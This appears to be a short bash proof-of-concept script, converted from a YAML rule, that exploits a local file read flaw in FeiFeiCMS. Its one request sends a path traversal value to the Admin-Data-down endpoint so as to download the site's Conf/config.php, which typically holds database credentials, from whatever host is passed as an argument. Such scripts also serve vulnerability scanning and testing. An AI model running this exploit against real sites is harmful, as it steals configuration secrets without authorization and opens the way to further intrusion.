#!/bin/bash
# Converted from pocs\feifeicms-lfr.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php?s=Admin-Data-down&id=../../Conf/config.php"
